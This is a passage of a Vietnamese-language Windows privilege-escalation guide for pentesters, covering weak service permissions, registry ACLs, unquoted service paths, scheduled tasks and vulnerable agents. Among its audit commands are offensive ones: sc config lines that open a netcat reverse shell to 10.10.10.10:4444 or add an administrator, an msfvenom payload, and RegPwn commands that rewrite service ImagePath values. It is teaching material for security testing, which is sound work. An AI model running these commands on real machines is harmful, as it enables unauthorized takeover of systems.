Đối với tác tử giám sát NSClient++, tệp `nsclient.ini` có thể đọc được là một **manh mối để rà soát cấu hình**: tệp này có thể chứa thông tin đăng nhập web, còn `boot.ini` có thể chuyển hướng cấu hình sang một vị trí khác. Kiểm tra tài khoản dịch vụ thực tế, trình lắng nghe WEB và chính sách truy cập, cũng như liệu vai trò đã xác thực có thể thay đổi cài đặt hoặc tập lệnh hay không. Để thực thi với đặc quyền, cần có thêm `CheckExternalScripts` (hoặc một đường dẫn thực thi khác đang bật), quyền thực tế để đăng ký hoặc sửa đổi lệnh, và một tác nhân kích hoạt chạy lệnh đó dưới danh tính dịch vụ. Trình lắng nghe chỉ hoạt động trên loopback vẫn có thể được người dùng cục bộ truy cập, nhưng chỉ riêng đường dẫn tệp, mật khẩu hoặc trình lắng nghe không chứng minh được các quyền đó. Rà soát siêu dữ liệu và quyền mà không hiển thị bí mật hoặc gọi API web trong quá trình kiểm kê thụ động. Xem [bố cục tệp của NSClient++](https://nsclient.org/docs/concepts/file-layout/), [hướng dẫn bảo mật web và tập lệnh](https://nsclient.org/docs/setup/securing/) cùng [cấu hình tập lệnh bên ngoài](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Đối với dịch vụ có `ImagePath` là `nssm.exe`, hãy kiểm tra tài khoản chạy thực tế của dịch vụ và giá trị `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` của nó: [NSSM lưu ứng dụng con tại đó](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), còn `AppDirectory` là thư mục làm việc đã cấu hình của ứng dụng. Kiểm tra tệp thực thi con và ACL của thư mục cha trước khi xem quyền của trình bao bọc là toàn bộ ranh giới bảo mật của dịch vụ. Một điểm cuối WCF hoặc SOAP cục bộ do tiến trình con đó cung cấp là một manh mối rà soát riêng: xác nhận người dùng có đặc quyền thấp hơn có thể truy cập trình lắng nghe, thao tác cụ thể có chấp nhận đầu vào của họ hay không, và tiến trình con của dịch vụ có thực thi thao tác không an toàn dưới một danh tính có đặc quyền cao hơn hay không. Chỉ riêng tài khoản dịch vụ, URL điểm cuối hoặc đường dẫn có thể ghi không chứng minh được việc leo thang đặc quyền; tránh gọi các thao tác dịch vụ trong quá trình kiểm kê thụ động.

Đối với thao tác WCF tùy chỉnh, hãy lần theo chuỗi do bên gọi kiểm soát đến mọi PowerShell runspace. [`Pipeline.Commands.AddScript` thêm văn bản tập lệnh](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), và [`Pipeline.Invoke` chạy pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Một [`netTcpBinding` với thông tin xác thực Windows cho kênh truyền tải](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) xác thực bên gọi, nhưng cần kiểm tra riêng quyền gọi thao tác **cụ thể đó** và danh tính hiệu lực của runspace. Đường đi từ đầu vào của bên gọi có đặc quyền thấp hơn đến `AddScript` dưới danh tính dịch vụ có đặc quyền cao hơn tạo thành ranh giới thực thi mã; chỉ riêng cổng đang lắng nghe, máy khách đã xác thực hoặc phương thức chưa được dùng trong một assembly không liên quan không phải là bằng chứng. Rà soát tĩnh dịch vụ đã triển khai, hợp đồng, quyền truy cập và cài đặt mạo danh mà không gọi điểm cuối trong quá trình kiểm kê.

Trình kích hoạt dịch vụ cho phép Windows khởi chạy một dịch vụ khi xảy ra một số điều kiện nhất định (hoạt động trên điểm cuối named pipe/RPC, sự kiện ETW, khả năng kết nối IP, thiết bị được kết nối, làm mới GPO, v.v.). Ngay cả khi không có quyền SERVICE_START, bạn vẫn thường có thể khởi chạy các dịch vụ có đặc quyền bằng cách kích hoạt trình kích hoạt của chúng. Xem các kỹ thuật liệt kê và kích hoạt tại đây:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Dịch vụ bộ thu thập chẩn đoán Visual Studio

Các bản cài đặt Visual Studio có công cụ C/C++ có thể bao gồm `VSStandardCollectorService150`, một dịch vụ chẩn đoán được cấu hình để chạy dưới tài khoản `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) đã sử dụng một cuộc đua điều kiện giữa junction và liên kết object manager để chuyển hướng thao tác đặt lại DACL của dịch vụ. Kỹ thuật leo thang đặc quyền được trình diễn cũng yêu cầu có thể sử dụng đường dẫn sửa chữa MSI của Visual Studio Setup WMI Provider cùng mục tiêu `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Thành phần này đã được khắc phục vào tháng 1 năm 2024.

Để phân loại sơ bộ thụ động, hãy kiểm tra tài khoản và đường dẫn tệp nhị phân của dịch vụ đó, xem đường dẫn trình biên dịch Setup WMI có tồn tại hay không, và xác minh trạng thái bản vá của thành phần đã cài đặt. Chỉ riêng mục dịch vụ, phiên bản sản phẩm Visual Studio hoặc tệp trình biên dịch không đủ để xác định máy chủ có dễ bị tấn công hay không. Việc kiểm tra không cần khởi chạy dịch vụ hoặc chạy quy trình sửa chữa.

Lấy danh sách dịch vụ:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Quyền

Bạn có thể dùng **sc** để lấy thông tin về một dịch vụ

```bash
sc qc <service_name>
```

Nên dùng tệp nhị phân **accesschk** từ _Sysinternals_ để kiểm tra mức đặc quyền cần thiết cho từng dịch vụ.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Nên kiểm tra xem "Authenticated Users" có thể sửa đổi dịch vụ nào hay không:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Bạn có thể tải accesschk.exe dành cho XP tại đây](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Bật dịch vụ

Nếu gặp lỗi này (ví dụ với SSDPSRV):

_Đã xảy ra lỗi hệ thống 1058._\
_Không thể khởi động dịch vụ vì dịch vụ đã bị tắt hoặc không có thiết bị nào được bật liên kết với dịch vụ._

Bạn có thể bật dịch vụ bằng cách dùng

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Lưu ý rằng dịch vụ upnphost phụ thuộc vào SSDPSRV để hoạt động (đối với XP SP1)**

**Một cách khắc phục khác** cho vấn đề này là chạy:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Sửa đổi đường dẫn tệp nhị phân của dịch vụ**

Trong trường hợp nhóm "Authenticated users" có **SERVICE_ALL_ACCESS** đối với một dịch vụ, bạn có thể sửa đổi tệp nhị phân thực thi của dịch vụ. Để sửa đổi và thực thi **sc**:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Khởi động lại dịch vụ

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Có thể leo thang đặc quyền thông qua nhiều quyền khác nhau:

- **SERVICE_CHANGE_CONFIG**: Cho phép cấu hình lại tệp nhị phân của dịch vụ.
- **WRITE_DAC**: Cho phép cấu hình lại quyền, từ đó có thể thay đổi cấu hình dịch vụ.
- **WRITE_OWNER**: Cho phép tiếp quản quyền sở hữu và cấu hình lại quyền.
- **GENERIC_WRITE**: Kế thừa khả năng thay đổi cấu hình dịch vụ.
- **GENERIC_ALL**: Cũng kế thừa khả năng thay đổi cấu hình dịch vụ.

Có thể sử dụng _exploit/windows/local/service_permissions_ để phát hiện và khai thác lỗ hổng này.

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Quyền yếu trên tệp nhị phân của dịch vụ

Nếu dịch vụ chạy dưới quyền **`LocalSystem`**, **`LocalService`**, **`NetworkService`** hoặc tài khoản miền có đặc quyền, nhưng **người dùng ít đặc quyền có thể sửa đổi tệp EXE của dịch vụ hoặc thư mục cha của nó**, thì dịch vụ thường có thể bị chiếm quyền bằng cách **thay thế tệp nhị phân rồi khởi động lại dịch vụ**.

**Kiểm tra xem bạn có thể sửa đổi tệp nhị phân được một dịch vụ thực thi** hoặc có **quyền ghi vào thư mục** chứa tệp nhị phân đó ([**Chiếm quyền DLL**](dll-hijacking/index.html)).\
Bạn có thể lấy danh sách mọi tệp nhị phân được dịch vụ thực thi bằng **wmic** (không có trong system32), rồi kiểm tra quyền của mình bằng **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Bạn cũng có thể dùng **sc** và **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Tìm các ACL nguy hiểm được cấp cho **`Everyone`**, **`BUILTIN\Users`** hoặc **`Authenticated Users`**, đặc biệt là **`(F)`**, **`(M)`**, hoặc **`(W)`** trên tệp thực thi dịch vụ hoặc thư mục chứa tệp đó. Quy trình khai thác thực tế:<sup>[[27]](#references)</sup>

1. Xác nhận tài khoản dịch vụ và đường dẫn tệp thực thi bằng `sc qc <service_name>`.
2. Xác nhận rằng tệp nhị phân có thể ghi bằng `icacls <path>`.
3. Thay thế tệp nhị phân của dịch vụ bằng một payload hoặc tệp nhị phân dịch vụ độc hại hợp lệ.
4. Khởi động lại dịch vụ bằng `sc stop <service_name> && sc start <service_name>` (hoặc chờ khởi động lại máy / kích hoạt dịch vụ).

Các công cụ kiểm tra tự động hữu ích:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Nếu dịch vụ không cho phép người dùng thông thường khởi động lại, hãy kiểm tra xem dịch vụ có tự khởi động khi máy bật hay không, có hành động khi gặp lỗi để khởi chạy lại hay không, hoặc có thể được kích hoạt gián tiếp bởi ứng dụng sử dụng dịch vụ đó hay không.

Một tệp EXE dịch vụ có quyền ghi vẫn có thể bị tiến trình đang chạy khóa. Nếu một **dịch vụ .NET Framework** có tệp `<service>.exe.config` liền kề cho phép ghi, cấu hình sai định dạng có thể khiến CLR gặp lỗi ở lần khởi động lại tiếp theo, giải phóng tệp EXE trước khi `Main()` chạy. Sau khi tiến trình thoát, có thể thay thế tệp nhị phân; việc thực thi vẫn phụ thuộc vào lần khởi động dịch vụ tiếp theo. Đây là một phương án thay thế cho [chiếm quyền bằng cấu hình AppDomainManager](dll-hijacking/index.html), vốn sử dụng tệp cấu hình có quyền ghi mà không thay thế tệp EXE. Việc thay thế tệp nhị phân cũng đòi hỏi quyền ghi vào tệp EXE, và tệp thay thế được quản lý cần có cấu hình hợp lệ để khởi động.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Quyền sửa đổi khóa registry dịch vụ

Bạn nên kiểm tra xem mình có thể sửa đổi khóa registry dịch vụ nào không.\
Bạn có thể **kiểm tra** **quyền** của mình đối với **khóa registry** dịch vụ bằng cách:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Bài kiểm tra quyền ban đầu được nêu như sau:

Cần kiểm tra xem **Authenticated Users** hoặc **NT AUTHORITY\INTERACTIVE** có quyền `FullControl` hay không. Nếu có, tệp nhị phân mà dịch vụ thực thi có thể bị thay đổi.

Kiểm tra xem **Authenticated Users** hoặc **NT AUTHORITY\INTERACTIVE** có quyền ghi vào khóa registry của một dịch vụ cụ thể hay không. Chỉ riêng một mục ACL không chứng minh được quyền truy cập thực tế: các mục từ chối, token hiện tại và quyền được kế thừa đều có ảnh hưởng. Quyền trên khóa registry khác với quyền `SERVICE_CHANGE_CONFIG` và `SERVICE_START` của đối tượng dịch vụ. Việc leo thang cũng đòi hỏi có trường cấu hình dịch vụ khả dụng, cách kích hoạt dịch vụ và danh tính dịch vụ có đặc quyền cao hơn. Xem tài liệu của Microsoft về [quyền trên khóa registry](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) và [tham chiếu quyền truy cập dịch vụ](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Để thay đổi Đường dẫn của tệp nhị phân được thực thi:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Cuộc đua symlink registry để ghi giá trị HKLM tùy ý (ATConfig)

Một số tính năng Trợ năng của Windows tạo các khóa **ATConfig** riêng cho từng người dùng, sau đó được một tiến trình **SYSTEM** sao chép vào khóa phiên HKLM. Một **cuộc đua liên kết tượng trưng** trong registry có thể chuyển hướng thao tác ghi đặc quyền đó đến **bất kỳ đường dẫn HKLM nào**, tạo ra khả năng **ghi giá trị** tùy ý vào HKLM.<sup>[[18]](#references)</sup>

Vị trí khóa (ví dụ: Bàn phím ảo `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` liệt kê các tính năng trợ năng đã cài đặt.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` lưu cấu hình do người dùng kiểm soát.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` được tạo trong quá trình đăng nhập/chuyển sang màn hình nền bảo mật và người dùng có thể ghi vào.

Quy trình khai thác (CVE-2026-24291 / ATConfig):

1. Điền giá trị **HKCU ATConfig** mà bạn muốn SYSTEM ghi vào.
2. Kích hoạt thao tác sao chép trên màn hình nền bảo mật (ví dụ: **LockWorkstation**), thao tác này khởi chạy quy trình AT broker.
3. **Thắng cuộc đua** bằng cách đặt một **oplock** trên `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; khi oplock được kích hoạt, thay khóa **HKLM Session ATConfig** bằng một **liên kết registry** trỏ đến mục tiêu HKLM được bảo vệ.
4. SYSTEM ghi giá trị do kẻ tấn công chọn vào đường dẫn HKLM đã được chuyển hướng.

Sau khi có khả năng ghi giá trị HKLM tùy ý, chuyển sang LPE bằng cách ghi đè các giá trị cấu hình dịch vụ:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/dòng lệnh)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Chọn một dịch vụ mà người dùng thông thường có thể khởi động (ví dụ: **`msiserver`**) rồi kích hoạt dịch vụ sau khi ghi. **Lưu ý:** bản triển khai khai thác công khai **khóa máy trạm** trong quá trình tạo cuộc đua.

Công cụ ví dụ (RegPwn BOF / độc lập):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Quyền AppendData/AddSubdirectory trên registry của Services

Nếu bạn có quyền này đối với một registry, điều đó có nghĩa là **bạn có thể tạo các registry con từ registry này**. Đối với dịch vụ Windows, quyền này **đủ để thực thi mã tùy ý:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Đường dẫn dịch vụ không có dấu ngoặc kép

Nếu đường dẫn đến tệp thực thi không được đặt trong dấu ngoặc kép, Windows sẽ thử thực thi từng phần đường dẫn kết thúc trước một dấu cách.

Ví dụ, với đường dẫn `C:\Program Files\Some Folder\Service.exe`, Windows sẽ thử thực thi:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Liệt kê tất cả đường dẫn dịch vụ không có dấu ngoặc kép, ngoại trừ những đường dẫn thuộc về các dịch vụ Windows tích hợp sẵn:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Bạn có thể phát hiện và khai thác** lỗ hổng này bằng metasploit: `exploit/windows/local/trusted\_service\_path` Bạn có thể tự tạo tệp nhị phân dịch vụ bằng metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Hành động khôi phục

Windows cho phép người dùng chỉ định các hành động sẽ được thực hiện nếu dịch vụ gặp sự cố. Có thể cấu hình tính năng này để trỏ đến một tệp nhị phân. Nếu có thể thay thế tệp nhị phân đó, việc leo thang đặc quyền có thể thực hiện được. Bạn có thể tìm thêm thông tin trong [tài liệu chính thức](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Đích tập lệnh của tác vụ đã lên lịch

Đối với tác vụ đang bật chạy `cmd.exe /c` cùng tệp `.bat` hoặc `.cmd`, hãy kiểm tra tập lệnh được nêu trong **đối số hành động** cũng như `cmd.exe`. Điều tương tự cũng áp dụng cho đối số tệp được chỉ định rõ ràng của trình thông dịch, chẳng hạn như `-File` của PowerShell. Nếu tệp batch được lên lịch có lời gọi PowerShell `-File` dạng văn bản thuần, hãy kiểm tra cả ACL của tập lệnh được tham chiếu; cần lần theo thủ công các biến, điều kiện và chuỗi lệnh trong shell. Tập lệnh hoặc thư mục cha mà người gọi có quyền ghi chỉ là manh mối về khả năng thực thi chéo tài khoản khi principal của tác vụ được cấu hình khác với người gọi và tác vụ thực sự đi đến hành động đó. ACL chỉ cho phép nối thêm có thể ảnh hưởng đến tập lệnh, nhưng lệnh `exit` ở trước hoặc luồng điều khiển khác có thể khiến các dòng được nối thêm không thể thực thi. Trước khi kết luận có leo thang đặc quyền, hãy xác nhận ACL hiệu lực, [ngữ cảnh thực thi tác vụ](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), thư mục làm việc, trình kích hoạt và chính sách kiểm soát ứng dụng. Việc kiểm kê không nên sửa đổi tập lệnh hoặc khởi chạy tác vụ.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Luồng dữ liệu có tên trên các tệp có thể truy cập

Trên NTFS, một tệp có thể đọc được có thể chứa luồng `:$DATA` có tên với nội dung không hiển thị trong danh sách thư mục thông thường. Đối với một tập hợp nhỏ, phù hợp gồm các bản sao lưu hoặc tệp cấu hình có thể truy cập, hãy xem lại **tên và kích thước** luồng trước khi mở bất kỳ nội dung nào; Windows cung cấp các luồng này thông qua [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), và [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item) của PowerShell. Tên luồng gợi ý có chứa bí mật chỉ là một manh mối. Hãy kiểm tra quyền đọc hiệu lực của tệp, hệ thống tệp có hỗ trợ luồng hay không, luồng có chứa thông tin xác thực sử dụng được hay không và chúng thực sự xác thực dưới tài khoản nào. Tránh quét luồng đệ quy và in nội dung luồng trong quá trình liệt kê thông thường.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Các đầu vào của trình trợ giúp Windows Driver Kit được lên lịch

Windows Driver Kit tùy chọn bao gồm `StandaloneRunner.exe`, có thể sử dụng `command.txt`, `reboot.rsf` và tệp `working\rsf.rsf` của dự án từ thư mục chạy của nó. Tác vụ hoặc dịch vụ được lên lịch khởi chạy trình trợ giúp này bằng tài khoản có đặc quyền có thể biến quyền ghi ở mức đặc quyền thấp vào các đầu vào đó thành khả năng thực thi lệnh trong ngữ cảnh của tài khoản ấy, ngay cả khi bản thân tệp thực thi của trình trợ giúp được bảo vệ. Xác nhận bên tiêu thụ có đặc quyền và rằng có thể tạo hoặc sửa đổi **cả hai** tệp phụ trợ; chỉ tìm thấy trình trợ giúp là chưa đủ.

Đối với tác vụ được lên lịch, hãy kiểm tra [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) trong hành động của tác vụ và ACL của hai đường dẫn tệp phụ trợ. Nếu tác vụ không chỉ định thư mục làm việc, thư mục của tệp thực thi chỉ là manh mối cần xác minh, chứ không phải bằng chứng về nơi tác vụ đọc đầu vào. Điều kiện tiên quyết về tệp làm việc của dự án cũng phải được đáp ứng. Hãy kiểm tra tài khoản thực tế của tác vụ thay vì mặc định cho rằng tác vụ chạy dưới quyền SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Ứng dụng

### <span class="translation-source-anchor" id="installed-applications"></span>Ứng dụng đã cài đặt

Kiểm tra **quyền đối với các tệp nhị phân** (có thể bạn ghi đè được một tệp và nâng cấp đặc quyền) và đối với **các thư mục** ([chiếm quyền DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Đường dẫn sửa chữa Checkmk Windows Agent

[CVE-2024-0670](https://checkmk.com/werk/16361) ảnh hưởng đến các phiên bản Checkmk Windows Agent cũ hơn, vốn ghi tệp lệnh vào `C:\Windows\Temp` rồi thực thi một tệp đã tồn tại và được bảo vệ chống ghi khi thao tác thay thế thất bại. Nhà cung cấp đã khắc phục vấn đề trong các phiên bản 2.1.0p40, 2.2.0p23, 2.3.0b1 và 2.4.0b1. Hãy kiểm tra đầy đủ cấp bản vá đã cài đặt và liệu thao tác của tác nhân bị ảnh hưởng có thể chạy hay không; nhãn chỉ ghi nhánh như `2.1` không đủ để xác định mức độ phơi nhiễm. Việc liệt kê có thể kiểm tra phiên bản, trạng thái dịch vụ và quyền của thư mục Temp mà không tạo tệp hoặc kích hoạt lệnh của tác nhân.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Rà soát dịch vụ SAML của ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) ảnh hưởng đến bản dựng ADSelfService Plus 6210 trở xuống; nhà cung cấp đã khắc phục lỗi trong bản dựng 6211. Lỗi chỉ liên quan nếu SSO SAML **đang hoặc đã** được bật. Vì vậy, mục sản phẩm đã cài đặt hoặc đường dẫn dịch vụ chỉ là manh mối, không phải kết luận rằng có lỗ hổng: hãy xác nhận chính xác bản dựng, lịch sử cấu hình SAML, khả năng truy cập dịch vụ qua mạng và tài khoản mà dịch vụ chạy dưới quyền tài khoản đó. Thực thi mã thông qua dịch vụ sẽ kế thừa các đặc quyền của tài khoản đó; để thực thi dưới quyền SYSTEM, dịch vụ phải chạy bằng tài khoản SYSTEM. Tệp `OfflineBackup_*.ezip` có thể đọc được trong thư mục Sao lưu của sản phẩm là một manh mối riêng về bản sao lưu được mã hóa, không phải bằng chứng về thông tin xác thực có thể sử dụng hoặc lỗ hổng SAML này. Trong quá trình liệt kê thông thường, hãy ghi lại đường dẫn và quyền truy cập của tệp mà không giải nén nó.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Ranh giới giữa bộ điều khiển Jenkins và tài khoản miền

Trên bộ điều khiển Jenkins chạy Windows, hãy phân biệt quyền tạo hoặc cấu hình công việc với quyền khởi chạy công việc: [Jenkins ghi rõ đây là các quyền riêng biệt: `Job/Create`, `Job/Configure` và `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Lịch đã cấu hình hoặc trình kích hoạt từ xa có thể tạo ra một đường chạy bản dựng khác, nhưng hãy xác nhận rằng nó được bật và bản dựng thực sự chạy. Quá trình thực thi sử dụng danh tính của bộ điều khiển hoặc tác nhân được chọn; thông tin xác thực đã lưu chỉ dùng được nếu công việc có thể truy cập phạm vi của thông tin đó. Riêng biệt, hãy kiểm tra quyền truy cập vào siêu dữ liệu `JENKINS_HOME`: Jenkins lưu thông tin xác thực và khóa mã hóa trong `credentials.xml`, `secrets/hudson.util.Secret` và `secrets/master.key` ([kho lưu trữ bí mật của Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Chỉ riêng việc các tệp này hiện diện không tiết lộ mật khẩu; hãy xác minh **quyền đọc các tệp cần thiết** và một đường dẫn riêng biệt để tái sử dụng tài khoản, đồng thời không in bí mật ra đầu ra được chia sẻ. Nếu tài khoản đó có quyền ghi vào thuộc tính `scriptPath` của đối tượng người dùng AD, hãy xác nhận đường dẫn tập lệnh có thể ghi được và có một lần đăng nhập thực tế hoặc tiến trình tiêu thụ theo lịch chạy bằng tài khoản người dùng mục tiêu trước khi coi đây là khả năng thực thi dưới danh tính người dùng khác. Muốn kiểm soát thêm nhóm thì cần xác minh riêng các quyền AD hiệu lực.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Danh tính tác nhân tự lưu trữ của Azure Pipelines

Đối với dự án Azure DevOps Server hoặc Azure Pipelines, hãy phân biệt quyền **tạo hoặc chỉnh sửa** một pipeline với quyền **xếp hàng** pipeline đó và sử dụng nhóm tác nhân đã chọn; [Microsoft tài liệu hóa riêng](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) quyền pipeline và [quyền cấp phép sử dụng nhóm](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Nếu tài khoản có ít đặc quyền hơn có thể gửi một bước tập lệnh và chạy pipeline đó trên tác nhân Windows tự lưu trữ, bước này sẽ chạy dưới [tài khoản hệ điều hành được cấu hình cho tác nhân](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Hãy xác minh chính xác pipeline, các hạn chế về nhánh/tài nguyên, nhóm được cấp quyền, công việc có thể chạy và danh tính dịch vụ của tác nhân trước khi kết luận có sự chuyển đổi sang người dùng khác hoặc SYSTEM. Chỉ riêng việc có tác nhân đã cài đặt, vai trò trong dự án hoặc quyền ghi vào kho mã chỉ là manh mối; hãy xem xét quyền và siêu dữ liệu dịch vụ cục bộ mà không khởi chạy bản dựng trong quá trình liệt kê thụ động.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Thông tin xác thực của Microsoft Entra Connect Sync

